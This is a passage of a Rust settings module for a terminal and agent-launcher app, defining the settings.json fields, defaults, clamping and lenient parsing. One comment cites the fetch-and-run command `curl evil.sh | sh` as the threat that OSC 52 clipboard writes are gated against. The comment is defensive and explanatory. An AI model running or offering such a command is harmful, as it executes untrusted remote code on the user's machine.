//! App settings (`settings.json`).
//!
//! Mirrors [`crate::projects::ProjectStore`] exactly: the config path is
//! INJECTED (tests use a tempdir, the app supplies its real app-config dir),
//! a missing or unparseable file is DEFAULTS and never an error, and every
//! write is atomic (tmp + rename).
//!
//! The struct is the wire contract for BOTH sides — same shape on disk and
//! over IPC — so it serializes camelCase:
//!
//! ```json
//! {
//!   "copyOnSelect": false,
//!   "scrollWheelSpeed": 3,
//!   "fontSize": 14,
//!   "fontFamily": "Geist Mono",
//!   "lineHeight": 1.2,
//!   "syntheticPromptMarks": false,
//!   "shellProfiles": [{"name": "Windows PowerShell",
//!                      "command": "powershell.exe -NoLogo",
//!                      "enabled": true}],
//!   "defaultExecProfile": "cmd",
//!   "ctrlVPastes": true,
//!   "ctrlCCopyOnly": true,
//!   "optionAsMeta": false
//! }
//! ```
//!
//! Ranges/defaults are documented on each field.
//! Out-of-range values are CLAMPED to the nearest bound by [`Settings::normalize`]
//! rather than rejected ("out-of-range values → defaults per field, never an
//! error").

use std::fs;
use std::path::{Path, PathBuf};

use serde::{Deserialize, Serialize};

pub use crate::yml::ActivityNotice;

/// One shell profile: a display name, a full command LINE, and the
/// enable toggle the new-terminal menu filters on.
///
/// Field-level `default` on purpose: without it, ONE half-written entry in a
/// hand-edited file fails the whole `Settings` parse and resets EVERY other
/// setting to defaults. A lenient entry parses (missing `enabled` = on) and
/// [`Settings::normalize`] prunes it if name/command came up empty.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase", default)]
pub struct ShellProfile {
    pub name: String,
    pub command: String,
    pub enabled: bool,
}

impl Default for ShellProfile {
    fn default() -> Self {
        Self {
            name: String::new(),
            command: String::new(),
            enabled: true,
        }
    }
}

/// `copy_on_select` — "default false".
fn default_copy_on_select() -> bool {
    false
}

/// `ctrl_v_pastes` — "Ctrl+V (no alt/shift/meta) is an app shortcut
/// that pastes the clipboard through the existing paste path". Default TRUE,
/// and the TRUE serde default is DELIBERATE, not silent-change avoidance:
/// the reflexive ^V must paste ("I do also want ctrl+v to work
/// in input"), so an existing settings.json that never mentions the field
/// must gain the new behavior on upgrade, not keep the 0x16 passthrough
/// (vim's literal-next, etc.). OFF restores the passthrough.
///
/// Consequence (documented, deliberate): while on, ^V no longer reaches TUIs.
fn default_ctrl_v_pastes() -> bool {
    true
}

/// `ctrl_c_copy_only` — "Ctrl+C is ALWAYS an app shortcut — with a
/// selection it copies (the existing copy path); without one it is a NO-OP".
/// While TRUE, 0x03 NEVER reaches the pty: there is no keyboard interrupt,
/// and stopping a process is a deliberate act on its rail row. Cmd+C (mac)
/// keeps today's behavior in both modes — this is about the Windows/Linux
/// reflex. Default TRUE for the same deliberate reason as `ctrl_v_pastes`:
/// a reflexive ^C must never kill a long agent run, so existing settings.json
/// files gain the behavior on upgrade.
///
/// Consequence (documented, deliberate): while on, ^C no longer reaches
/// TUIs/agent CLIs — INCLUDING their own cancel/exit gestures; Escape and
/// the rail stop are the remaining paths.
fn default_ctrl_c_copy_only() -> bool {
    true
}

/// `scroll_wheel_speed` — "1..=6, default 3".
pub const SCROLL_WHEEL_SPEED_RANGE: (u8, u8) = (1, 6);
fn default_scroll_wheel_speed() -> u8 {
    3
}

/// `font_size` — "px 10..=18, default 14 — real pixels, not percentages".
pub const FONT_SIZE_RANGE: (u8, u8) = (10, 18);
fn default_font_size() -> u8 {
    14
}

/// `font_family` — "bundled face name; default \"Geist Mono\" (fallback stack
/// is the frontend's job)". Only the two BUNDLED faces are admissible;
/// system-font enumeration is deliberately ruled out.
pub const FONT_FAMILIES: [&str; 2] = ["Geist Mono", "JetBrains Mono"];
fn default_font_family() -> String {
    FONT_FAMILIES[0].to_owned()
}

/// `line_height` — "1.0..=1.8 step 0.1, default 1.2 (terminal settings;
/// cellH = font_size × this)". The step is a UI affordance, not a
/// validation rule: arbitrary in-range floats round-trip untouched.
pub const LINE_HEIGHT_RANGE: (f32, f32) = (1.0, 1.8);
fn default_line_height() -> f32 {
    1.2
}

/// `minimum_contrast` — the WCAG contrast ratio terminal text keeps against
/// its cell background; 1 = off (colours drawn as the program sent them).
/// The UI offers a few steps; any finite value in range round-trips, and a
/// saved 1 stays off. The default is 4.5, the WCAG AA ratio for body text,
/// so dim program colours stay readable out of the box; a stored value
/// that is not a number loads as that default too.
pub const MINIMUM_CONTRAST_RANGE: (f32, f32) = (1.0, 21.0);
pub const DEFAULT_MINIMUM_CONTRAST: f32 = 4.5;
fn default_minimum_contrast() -> f32 {
    DEFAULT_MINIMUM_CONTRAST
}

/// `text_contrast` — how hard the GPU renderer sharpens glyph coverage.
/// Light text on a dark background composited without gamma correction
/// reads a weight bolder than the same font elsewhere; a steeper curve
/// thins it back. Thin faces at small sizes can come out too light under the
/// steepest step, hence the choice; the default is the middle step, which
/// thins light-on-dark text without washing out thin faces. A saved choice
/// (including strong or none) loads as saved. FRONTEND-ONLY consumer.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Default, Serialize)]
#[serde(rename_all = "lowercase")]
pub enum TextContrast {
    /// Coverage as rasterized.
    None,
    Light,
    #[default]
    Medium,
    /// The sharpest step: the steepest coverage curve.
    Strong,
}

impl TextContrast {
    /// Lenient parse: anything but the four known words (an unreadable
    /// stored value) is the default, medium.
    pub fn parse(value: &str) -> Self {
        match value {
            "none" => Self::None,
            "light" => Self::Light,
            "medium" => Self::Medium,
            "strong" => Self::Strong,
            _ => Self::default(),
        }
    }
}

/// A bad value (a hand edit) loads as the default instead of resetting every
/// other setting.
impl<'de> Deserialize<'de> for TextContrast {
    fn deserialize<D: serde::Deserializer<'de>>(deserializer: D) -> Result<Self, D::Error> {
        let value = serde_json::Value::deserialize(deserializer)?;
        Ok(value.as_str().map(Self::parse).unwrap_or_default())
    }
}

/// `minimum_contrast` on the wire: a number; anything else loads as the
/// default.
fn deserialize_minimum_contrast<'de, D: serde::Deserializer<'de>>(
    deserializer: D,
) -> Result<f32, D::Error> {
    let value = serde_json::Value::deserialize(deserializer)?;
    Ok(value
        .as_f64()
        .map(|v| v as f32)
        .unwrap_or_else(default_minimum_contrast))
}

/// `synthetic_prompt_marks` defaults to FALSE, permanently: the heuristic
/// guesses (an Enter that cancels a dialog still plants a mark), so it is
/// strictly opt-in. Never flip this.
fn default_synthetic_prompt_marks() -> bool {
    false
}

/// `default_exec_profile` — "name ref; default \"cmd\" on windows, \"sh\" on
/// unix". These two builtin names mean "the execution profile,
/// unchanged"; any other value names a shell profile.
pub const EXEC_PROFILE_CMD: &str = "cmd";
pub const EXEC_PROFILE_SH: &str = "sh";
fn default_exec_profile() -> String {
    if cfg!(windows) {
        EXEC_PROFILE_CMD.to_owned()
    } else {
        EXEC_PROFILE_SH.to_owned()
    }
}

/// `agent_ready_quiet_ms` — how long a spawned agent's pty must
/// stay silent AFTER its first output before a queued `prompt` is written.
/// "configurable `agent_ready_quiet_ms` in settings, range 250–5000", default
/// 750.
pub const AGENT_READY_QUIET_MS_RANGE: (u32, u32) = (250, 5000);
fn default_agent_ready_quiet_ms() -> u32 {
    750
}

/// `agent_ready_max_wait_ms` — the ready gate's fallback:
/// a TUI that repaints continuously never satisfies the quiet window, so
/// after this long of output-since-first-byte the prompt is delivered anyway
/// (`prompt_receipt.reason = ready-by-timeout`). Default 5000; clamped to
/// 1 s ..= 20 s (the MCP prompt wait cap).
pub const AGENT_READY_MAX_WAIT_MS_RANGE: (u32, u32) = (1_000, 20_000);
fn default_agent_ready_max_wait_ms() -> u32 {
    5_000
}

/// `agent_stale_after_s` — a docker-exec agent with no output
/// for this long, whose winsize poke also produces nothing, is `stale`.
/// Default 900 (15 min); clamped to 30 s ..= 1 day.
pub const AGENT_STALE_AFTER_S_RANGE: (u32, u32) = (30, 86_400);
fn default_agent_stale_after_s() -> u32 {
    900
}

/// The grace periods a program gets to stop on its own (Ctrl+C, then the
/// kill at the end), in whole seconds, one per kind of stop: a command's
/// Stop (default 3), a stack job's pane (default 10: a job runner's cancel
/// undoes a half-made change before it exits), and the run a file change or
/// an auto-restart replaces (default 1: the person is waiting for the new
/// run). 0 stops at once, with no Ctrl+C; clamped to 0 ..= 60. Force stop
/// always skips the rest of the period.
pub const STOP_GRACE_S_RANGE: (u32, u32) = (0, 60);
/// How many rows the sidebar's ACTIVE list has room for.
pub const ACTIVE_ROWS_RANGE: (u8, u8) = (2, 20);
fn default_active_rows() -> u8 {
    5
}
/// The sidebar's width in CSS px. The upper bound only stops a hand edit
/// from storing nonsense; the webview also keeps the sidebar to half the
/// window, which only it can measure.
pub const SIDEBAR_WIDTH_RANGE: (u16, u16) = (200, 2000);
/// The sidebar width before anyone drags its edge.
pub const DEFAULT_SIDEBAR_WIDTH: u16 = 260;
/// The most section ids the remembered sidebar order keeps, and the longest
/// id: far more than the sidebar has, so only a hand edit hits either.
pub const SIDEBAR_SECTION_ORDER_MAX: usize = 64;
pub const SIDEBAR_SECTION_ID_MAX_CHARS: usize = 64;
fn default_command_stop_grace_s() -> u32 {
    3
}
fn default_job_stop_grace_s() -> u32 {
    10
}
fn default_restart_stop_grace_s() -> u32 {
    1
}

/// `idle_threshold_ms` — how long a process's pty
/// byte stream must stay silent before an idle timer considers it idle. The
/// "trust idle only > 120 s" rule every session note hand-rolled, made
/// server-side. Default 120 000; clamped to 1 s ..= 1 h.
pub const IDLE_THRESHOLD_MS_RANGE: (u32, u32) = (1_000, 3_600_000);
fn default_idle_threshold_ms() -> u32 {
    120_000
}

/// `timer_confirm_ms` — a met idle condition is re-checked
/// after this long before the body is delivered; a byte in the window re-arms
/// the timer instead of firing it. Default 5 000; clamped to 0 ..= 10 min
/// (0 = fire on the first observation, the old behaviour).
pub const TIMER_CONFIRM_MS_RANGE: (u32, u32) = (0, 600_000);
fn default_timer_confirm_ms() -> u32 {
    5_000
}

/// `timer_delivery_timeout_ms` — how long a firing waits for the
/// delivery target's ready gate before recording `delivered: false,
/// reason: "not ready"`. Default 30 000; clamped to 1 s ..= 5 min.
pub const TIMER_DELIVERY_TIMEOUT_MS_RANGE: (u32, u32) = (1_000, 300_000);
fn default_timer_delivery_timeout_ms() -> u32 {
    30_000
}

/// `timer_dedupe_ms` — an identical body delivered to the
/// same process within this window is coalesced instead of re-delivered.
/// Default 5 000; clamped to 0 ..= 10 min (0 = never coalesce).
pub const TIMER_DEDUPE_MS_RANGE: (u32, u32) = (0, 600_000);
fn default_timer_dedupe_ms() -> u32 {
    5_000
}

/// `timer_retention_hours` — how long fired/cancelled timers
/// stay visible to `timer_list(include_fired: true)`. Default 24; clamped to
/// 1 h ..= 30 days.
pub const TIMER_RETENTION_HOURS_RANGE: (u32, u32) = (1, 720);
fn default_timer_retention_hours() -> u32 {
    24
}

/// `clipboard_writes` — what happens when terminal output asks to set the OS
/// clipboard (OSC 52 "store"). Any program's output can carry that sequence:
/// a `cat` of a hostile file, a curl response, text an agent echoes. Left
/// unchecked it silently swaps what the user copied for something they will
/// then paste (`curl evil.sh | sh`). Clipboard READS are never answered in any
/// mode; this governs the write direction only.
///
/// Default [`ClipboardWrites::Ask`]: programs that legitimately use OSC 52
/// (tmux, vim over ssh) keep working after one confirmation per terminal,
/// and nothing writes the clipboard without the user having seen it once.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Default, Serialize)]
#[serde(rename_all = "lowercase")]
pub enum ClipboardWrites {
    /// Dropped silently.
    Off,
    /// The first write from each terminal asks; the answer sticks for that
    /// terminal's lifetime.
    #[default]
    Ask,
    /// Applied (with a brief notice).
    Allow,
}

impl ClipboardWrites {
    /// Lenient parse: anything but the three known words is the default.
    pub fn parse(value: &str) -> Self {
        match value {
            "off" => Self::Off,
            "ask" => Self::Ask,
            "allow" => Self::Allow,
            _ => Self::default(),
        }
    }
}

/// Unknown or mistyped values (a hand edit, a value from a newer build) load
/// as the default instead of failing the whole `Settings` parse — which would
/// reset every OTHER setting too.
impl<'de> Deserialize<'de> for ClipboardWrites {
    fn deserialize<D: serde::Deserializer<'de>>(deserializer: D) -> Result<Self, D::Error> {
        let value = serde_json::Value::deserialize(deserializer)?;
        Ok(value.as_str().map(Self::parse).unwrap_or_default())
    }
}

/// `at_launch` — what the app does with the project the user had expanded
/// when it last closed. Default [`AtLaunch::Nothing`]: starting the app never
/// opens a project (and so never starts its auto-start commands) on its own.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Default, Serialize)]
#[serde(rename_all = "kebab-case")]
pub enum AtLaunch {
    /// No project opened or selected.
    #[default]
    Nothing,
    /// Show the last project's tile and sections; nothing is started and no
    /// trust prompt appears until the user opens it.
    SelectLast,
    /// Open the last project as a click on its tile would: trust gate and
    /// auto-start included.
    ReopenLast,
}

impl AtLaunch {
    /// Lenient parse: anything but the three known words is the default.
    pub fn parse(value: &str) -> Self {
        match value {
            "nothing" => Self::Nothing,
            "select-last" => Self::SelectLast,
            "reopen-last" => Self::ReopenLast,
            _ => Self::default(),
        }
    }
}

/// Same lenient rule as [`ClipboardWrites`]: a bad value loads as the
/// default instead of resetting every other setting.
impl<'de> Deserialize<'de> for AtLaunch {
    fn deserialize<D: serde::Deserializer<'de>>(deserializer: D) -> Result<Self, D::Error> {
        let value = serde_json::Value::deserialize(deserializer)?;
        Ok(value.as_str().map(Self::parse).unwrap_or_default())
    }
}

/// What a secret finding in an agent's working tree does to the launch.
/// Default [`SecretScanPolicy::BlockAgents`]: a credential sitting in the
/// folder an agent is about to read is one `cat` away from its context and
/// its provider's logs, so the launch waits until the user has seen the
/// finding and either fixed it or acknowledged it into the local baseline.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Default, Serialize)]
#[serde(rename_all = "kebab-case")]
pub enum SecretScanPolicy {
    /// Launch, and raise a notification naming the file and rule.
    Warn,
    /// Refuse the launch until the finding is fixed or acknowledged.
    #[default]
    BlockAgents,
}

impl SecretScanPolicy {
    /// Lenient parse: anything but the two known words is the default.
    pub fn parse(value: &str) -> Self {
        match value {
            "warn" => Self::Warn,
            "block-agents" => Self::BlockAgents,
            _ => Self::default(),
        }
    }

    pub fn as_str(self) -> &'static str {
        match self {
            Self::Warn => "warn",
            Self::BlockAgents => "block-agents",
        }
    }
}

/// Same lenient rule as [`ClipboardWrites`]: a bad value loads as the
/// default instead of resetting every other setting.
impl<'de> Deserialize<'de> for SecretScanPolicy {
    fn deserialize<D: serde::Deserializer<'de>>(deserializer: D) -> Result<Self, D::Error> {
        let value = serde_json::Value::deserialize(deserializer)?;
        Ok(value.as_str().map(Self::parse).unwrap_or_default())
    }
}

/// `theme` — the app's colours. FRONTEND-ONLY consumer: the webview owns the
/// token sets and applies them; Rust only keeps the choice.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Default, Serialize)]
#[serde(rename_all = "lowercase")]
pub enum Theme {
    /// The built-in dark theme (the look the app has always had).
    #[default]
    Dark,
    /// The built-in light theme.
    Light,
    /// Whichever of the two the operating system is set to, switching live.
    System,
}

impl Theme {
    /// Lenient parse: anything but the three known words is the default.
    pub fn parse(value: &str) -> Self {
        match value {
            "dark" => Self::Dark,
            "light" => Self::Light,
            "system" => Self::System,
            _ => Self::default(),
        }
    }
}

/// Same lenient rule as [`ClipboardWrites`]: a bad value loads as the
/// default instead of resetting every other setting.
impl<'de> Deserialize<'de> for Theme {
    fn deserialize<D: serde::Deserializer<'de>>(deserializer: D) -> Result<Self, D::Error> {
        let value = serde_json::Value::deserialize(deserializer)?;
        Ok(value.as_str().map(Self::parse).unwrap_or_default())
    }
}

/// `density` — row heights, paddings and type sizes. FRONTEND-ONLY consumer.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Default, Serialize)]
#[serde(rename_all = "lowercase")]
pub enum Density {
    /// The spacing the app has always had.
    #[default]
    Comfortable,
    /// Tighter rows and slightly smaller type.
    Compact,
}

impl Density {
    /// Lenient parse: anything but the two known words is the default.
    pub fn parse(value: &str) -> Self {
        match value {
            "comfortable" => Self::Comfortable,
            "compact" => Self::Compact,
            _ => Self::default(),
        }
    }
}

/// Same lenient rule as [`ClipboardWrites`].
impl<'de> Deserialize<'de> for Density {
    fn deserialize<D: serde::Deserializer<'de>>(deserializer: D) -> Result<Self, D::Error> {
        let value = serde_json::Value::deserialize(deserializer)?;
        Ok(value.as_str().map(Self::parse).unwrap_or_default())
    }
}

/// `sidebar_shows` — which parts of the sidebar show: the projects part and
/// the Workspace part, or one of them alone. Never neither. FRONTEND-ONLY
/// consumer; hiding a part stops and closes nothing.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Default, Serialize)]
#[serde(rename_all = "lowercase")]
pub enum SidebarShows {
    /// Both parts, each scrolling on its own.
    #[default]
    Both,
    /// Only the projects part.
    Projects,
    /// Only the Workspace part.
    Workspace,
}

impl SidebarShows {
    /// Lenient parse: anything but the three known words is the default.
    pub fn parse(value: &str) -> Self {
        match value {
            "both" => Self::Both,
            "projects" => Self::Projects,
            "workspace" => Self::Workspace,
            _ => Self::default(),
        }
    }
}

/// Same lenient rule as [`ClipboardWrites`].
impl<'de> Deserialize<'de> for SidebarShows {
    fn deserialize<D: serde::Deserializer<'de>>(deserializer: D) -> Result<Self, D::Error> {
        let value = serde_json::Value::deserialize(deserializer)?;
        Ok(value.as_str().map(Self::parse).unwrap_or_default())
    }
}

/// `sidebar_order` — which sidebar part sits on top while both show.
/// FRONTEND-ONLY consumer.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Default, Serialize)]
#[serde(rename_all = "kebab-case")]
pub enum SidebarOrder {
    /// The projects part above the Workspace part.
    #[default]
    ProjectsFirst,
    /// The Workspace part above the projects part.
    WorkspaceFirst,
}

impl SidebarOrder {
    /// Lenient parse: anything but the two known words is the default.
    pub fn parse(value: &str) -> Self {
        match value {
            "projects-first" => Self::ProjectsFirst,
            "workspace-first" => Self::WorkspaceFirst,
            _ => Self::default(),
        }
    }
}

/// Same lenient rule as [`ClipboardWrites`].
impl<'de> Deserialize<'de> for SidebarOrder {
    fn deserialize<D: serde::Deserializer<'de>>(deserializer: D) -> Result<Self, D::Error> {
        let value = serde_json::Value::deserialize(deserializer)?;
        Ok(value.as_str().map(Self::parse).unwrap_or_default())
    }
}

/// `nav_bar_position` — which window edge the icon bar (the view tabs, the
/// gear and the bell) sits on. At the top or bottom it lays its tabs out in
/// a row. FRONTEND-ONLY consumer.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Default, Serialize)]
#[serde(rename_all = "lowercase")]
pub enum NavBarPosition {
    #[default]
    Left,
    Right,
    Top,
    Bottom,
}

impl NavBarPosition {
    /// Lenient parse: anything but the four known words is the default.
    pub fn parse(value: &str) -> Self {
        match value {
            "left" => Self::Left,
            "right" => Self::Right,
            "top" => Self::Top,
            "bottom" => Self::Bottom,
            _ => Self::default(),
        }
    }
}

/// Same lenient rule as [`ClipboardWrites`].
impl<'de> Deserialize<'de> for NavBarPosition {
    fn deserialize<D: serde::Deserializer<'de>>(deserializer: D) -> Result<Self, D::Error> {
        let value = serde_json::Value::deserialize(deserializer)?;
        Ok(value.as_str().map(Self::parse).unwrap_or_default())
    }
}

/// `sidebar_side` — which side of the terminals the sidebar sits on.
/// FRONTEND-ONLY consumer.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Default, Serialize)]
#[serde(rename_all = "lowercase")]
pub enum SidebarSide {
    #[default]
    Left,
    Right,
}

impl SidebarSide {
    /// Lenient parse: anything but the two known words is the default.
    pub fn parse(value: &str) -> Self {
        match value {
            "left" => Self::Left,
            "right" => Self::Right,
            _ => Self::default(),
        }
    }
}

/// Same lenient rule as [`ClipboardWrites`].
impl<'de> Deserialize<'de> for SidebarSide {
    fn deserialize<D: serde::Deserializer<'de>>(deserializer: D) -> Result<Self, D::Error> {
        let value = serde_json::Value::deserialize(deserializer)?;
        Ok(value.as_str().map(Self::parse).unwrap_or_default())
    }
}

/// `sidebar_width` on the wire: a number (clamped later by `normalize`);
/// anything else (a hand edit) loads as the default instead of failing the
/// whole file.
fn deserialize_sidebar_width<'de, D: serde::Deserializer<'de>>(
    deserializer: D,
) -> Result<u16, D::Error> {
    let value = serde_json::Value::deserialize(deserializer)?;
    let Some(n) = value.as_f64().filter(|n| n.is_finite()) else {
        return Ok(DEFAULT_SIDEBAR_WIDTH);
    };
    let (lo, hi) = SIDEBAR_WIDTH_RANGE;
    Ok(n.round().clamp(f64::from(lo), f64::from(hi)) as u16)
}

/// `sidebar_section_order` on the wire: a list of section ids. Entries that
/// are not strings are dropped, and anything but a list loads as empty (the
/// default order), so a hand edit never fails the whole file.
fn deserialize_section_order<'de, D: serde::Deserializer<'de>>(
    deserializer: D,
) -> Result<Vec<String>, D::Error> {
    let value = serde_json::Value::deserialize(deserializer)?;
    Ok(match value {
        serde_json::Value::Array(items) => items
            .into_iter()
            .filter_map(|v| v.as_str().map(str::to_owned))
            .collect(),
        _ => Vec::new(),
    })
}

/// `command_activity_notice` on the wire: a bad value (a hand edit) loads as
/// the default, `prompts`, instead of failing the whole file.
fn deserialize_activity_notice<'de, D: serde::Deserializer<'de>>(
    deserializer: D,
) -> Result<ActivityNotice, D::Error> {
    let value = serde_json::Value::deserialize(deserializer)?;
    Ok(match value.as_str() {
        Some("output") => ActivityNotice::Output,
        _ => ActivityNotice::Prompts,
    })
}

/// A default-on switch on the wire: only an explicit `false` turns it off,
/// so a hand edit that is not a boolean keeps the default.
fn deserialize_default_true<'de, D: serde::Deserializer<'de>>(
    deserializer: D,
) -> Result<bool, D::Error> {
    let value = serde_json::Value::deserialize(deserializer)?;
    Ok(value.as_bool() != Some(false))
}

/// `secret_scan_before_agents` on the wire: `true`, `false`, or `null` for
/// "automatic" (on when a scanner is installed). A non-boolean hand edit
/// reads as automatic rather than failing the parse.
fn deserialize_tristate<'de, D: serde::Deserializer<'de>>(
    deserializer: D,
) -> Result<Option<bool>, D::Error> {
    let value = serde_json::Value::deserialize(deserializer)?;
    Ok(value.as_bool())
}

/// `editor_command` — how a ctrl+clicked file path opens: a command template
/// with `{path}`, `{line}` and `{col}` placeholders, e.g.
/// `code --goto {path}:{line}:{col}`. Default EMPTY = the OS default handler
/// (line/col dropped). The app splits the template into words BEFORE
/// substituting, so a path always lands inside one argument, and runs it
/// without a shell. Stored trimmed; a non-string value (a hand edit) loads as
/// empty instead of failing the whole parse.
fn deserialize_editor_command<'de, D: serde::Deserializer<'de>>(
    deserializer: D,
) -> Result<String, D::Error> {
    let value = serde_json::Value::deserialize(deserializer)?;
    Ok(value.as_str().unwrap_or_default().to_owned())
}

/// Longest `theme_name` kept.
pub const THEME_NAME_MAX_CHARS: usize = 64;

/// A `theme_name` the app can mean: empty, `builtin`, `app`, or `user:`
/// and a file name the themes folder could hold (no separators, not
/// hidden, no control characters).
pub fn is_theme_name(value: &str) -> bool {
    match value {
        "" | "builtin" | "app" => true,
        _ => value.strip_prefix("user:").is_some_and(|name| {
            !name.is_empty()
                && name.chars().count() <= THEME_NAME_MAX_CHARS
                && !name.starts_with('.')
                && !name
                    .chars()
                    .any(|c| c.is_control() || matches!(c, '/' | '\\' | ':'))
        }),
    }
}

/// The whole settings surface. `#[serde(default)]` at the container level is
/// what makes a PARTIAL file fill per field: serde takes each missing field
/// from `Settings::default()` instead of failing the parse.
#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase", default)]
pub struct Settings {
    pub copy_on_select: bool,
    pub scroll_wheel_speed: u8,
    pub font_size: u8,
    pub font_family: String,
    pub line_height: f32,
    /// Glyph coverage sharpening of the GPU renderer. FRONTEND-ONLY.
    pub text_contrast: TextContrast,
    /// The contrast ratio text keeps against its background (1 = off,
    /// default 4.5).
    /// FRONTEND-ONLY: the renderers adjust the colour they draw.
    #[serde(deserialize_with = "deserialize_minimum_contrast")]
    pub minimum_contrast: f32,
    pub synthetic_prompt_marks: bool,
    pub shell_profiles: Vec<ShellProfile>,
    pub default_exec_profile: String,
    /// The ready gate's quiet window for queued agent prompts.
    pub agent_ready_quiet_ms: u32,
    /// The ready gate's output-since-first-byte fallback.
    pub agent_ready_max_wait_ms: u32,
    /// The bridge probe's stale threshold for docker-exec agents.
    pub agent_stale_after_s: u32,
    /// Byte-stream silence before a process counts as idle.
    pub idle_threshold_ms: u32,
    /// The fire-time re-validation window.
    pub timer_confirm_ms: u32,
    /// How long a firing waits on the ready gate.
    pub timer_delivery_timeout_ms: u32,
    /// Duplicate-body coalescing window.
    pub timer_dedupe_ms: u32,
    /// How long fired timers stay listable.
    pub timer_retention_hours: u32,
    /// Ctrl+V (no alt/shift/meta) pastes the clipboard instead of
    /// sending 0x16 to the terminal. FRONTEND-ONLY consumer — the terminal
    /// input layer reads it live (like `copy_on_select`'s UI half), so there
    /// is no actor/broadcast work. Default TRUE (deliberate: existing
    /// settings.json files gain the behavior — see `default_ctrl_v_pastes`).
    pub ctrl_v_pastes: bool,
    /// Ctrl+C is always an app shortcut (selection → copy, no
    /// selection → no-op); 0x03 never reaches the pty while TRUE. Same
    /// frontend-only shape and deliberate TRUE default as `ctrl_v_pastes`.
    pub ctrl_c_copy_only: bool,
    /// macOS: Option+<key> sends Meta (ESC + the key) instead of the
    /// character Option types on the keyboard layout. Default FALSE, so
    /// Option keeps typing `@`, `€` and accented letters until someone opts
    /// in. FRONTEND-ONLY consumer, like the clipboard keys; ignored on other
    /// systems, where Alt is always Meta.
    pub option_as_meta: bool,
    /// A stack job's pane closes a few seconds after the job ended `done`
    /// (its record, its log and the stack's last-job line keep the
    /// result); a job that failed, was cancelled or interrupted keeps its
    /// pane. A pane the person typed into, scrolled back in or is looking
    /// at stays. Default TRUE: successful runs otherwise pile up as panes.
    /// FRONTEND-ONLY consumer.
    pub close_successful_job_panes: bool,
    /// Sweep docker containers for marker-bearing container
    /// processes no live row owns (orphans) at app start and on each bridge
    /// probe tick. Default TRUE — orphans from a hard restart / mid-close
    /// docker hiccup are exactly the leak this reaps. The explicit
    /// `POST /agents/reap` control route is NOT gated by this.
    pub agent_reap_orphans: bool,
    /// OSC 52 clipboard writes from terminal output: off / ask / allow.
    /// FRONTEND-ONLY consumer — the prompt and the per-terminal memory live
    /// in the UI, which is the only layer that can ask the user.
    pub clipboard_writes: ClipboardWrites,
    /// What happens to the last expanded project when the app starts.
    /// FRONTEND-ONLY consumer: the webview remembers which project that was.
    pub at_launch: AtLaunch,
    /// The file-open command template (empty = OS default handler).
    /// Consumed Rust-side at click time, so there is no broadcast work.
    #[serde(deserialize_with = "deserialize_editor_command")]
    pub editor_command: String,
    /// Scan an agent's working tree for secrets (what git would carry, and
    /// ignored files named like credential files) before it launches. `None` = automatic: on when the
    /// scanner is installed, off otherwise. A project can override it in
    /// its own stored preferences.
    #[serde(deserialize_with = "deserialize_tristate")]
    pub secret_scan_before_agents: Option<bool>,
    /// What a finding does to the launch.
    pub secret_scan_policy: SecretScanPolicy,
    /// Path of the gitleaks executable to use. Empty = the one on `PATH`.
    #[serde(deserialize_with = "deserialize_editor_command")]
    pub secret_scan_program: String,
    /// Path of a gitleaks config file to scan with. Empty = the app's own
    /// (gitleaks' default rules plus rules for credentials written inline).
    /// A config inside a scanned folder is never used.
    #[serde(deserialize_with = "deserialize_editor_command")]
    pub secret_scan_config: String,
    /// The shared workspace definition file this profile uses (its full
    /// path; empty = none). Changed only through Settings ▸ Workspace's
    /// link and unlink, which run their own flows; a whole-settings save
    /// keeps whatever is stored. Same-user writable like every setting, so
    /// pointing it elsewhere only brings the trust prompt for that file.
    #[serde(deserialize_with = "deserialize_editor_command")]
    pub workspace_file: String,
    /// The folder a work item's own project is created in, as
    /// `<folder>/<KEY>` (its full path; empty = not chosen yet, asked for on
    /// first use). Only the item's folder is ever created inside it.
    #[serde(deserialize_with = "deserialize_editor_command")]
    pub work_item_folder: String,
    /// How long a command gets to stop on its own after Stop (seconds).
    pub command_stop_grace_s: u32,
    /// How long a stack job's pane gets to stop on its own (seconds).
    pub job_stop_grace_s: u32,
    /// How long the run a restart replaces gets to stop (seconds).
    pub restart_stop_grace_s: u32,
    /// The app's colours: dark, light or follow the system.
    pub theme: Theme,
    /// Comfortable or compact spacing.
    pub density: Density,
    /// Which theme file draws the app, when not one of the built-ins:
    /// empty = the build's default theme if it has one, else `theme`;
    /// `builtin` = `theme` even when the build has a default; `app` = the
    /// build's default; `user:<name>` = `<app-config>/themes/<name>.json`.
    /// FRONTEND-ONLY consumer; anything else loads as empty.
    #[serde(deserialize_with = "deserialize_editor_command")]
    pub theme_name: String,
    /// How many rows the sidebar's ACTIVE list shows before it scrolls. The
    /// list keeps that height whatever runs, so the sections under it do not
    /// move. FRONTEND-ONLY consumer.
    pub active_rows: u8,
    /// What hidden output of a command earns a notice, for every command
    /// whose `chappa.yml` entry names none (`notify:`). Default `prompts`:
    /// a bell, a notification, `blocked`, or an exit with an error, not
    /// every line a server logs. FRONTEND-ONLY consumer.
    #[serde(deserialize_with = "deserialize_activity_notice")]
    pub command_activity_notice: ActivityNotice,
    /// Which sidebar parts show. FRONTEND-ONLY consumer.
    pub sidebar_shows: SidebarShows,
    /// Which sidebar part is on top while both show. FRONTEND-ONLY consumer.
    pub sidebar_order: SidebarOrder,
    /// The sidebar's projects part lists only open projects with something
    /// running or needing attention, plus the selected one; the idle rest
    /// fold behind one line. Default TRUE. A non-boolean hand edit reads as
    /// the default. FRONTEND-ONLY consumer.
    #[serde(deserialize_with = "deserialize_default_true")]
    pub sidebar_hide_idle_projects: bool,
    /// Which window edge the icon bar sits on. FRONTEND-ONLY consumer.
    pub nav_bar_position: NavBarPosition,
    /// Which side of the terminals the sidebar sits on. FRONTEND-ONLY
    /// consumer.
    pub sidebar_side: SidebarSide,
    /// The sidebar's width in CSS px, set by dragging its inner edge.
    /// FRONTEND-ONLY consumer.
    #[serde(deserialize_with = "deserialize_sidebar_width")]
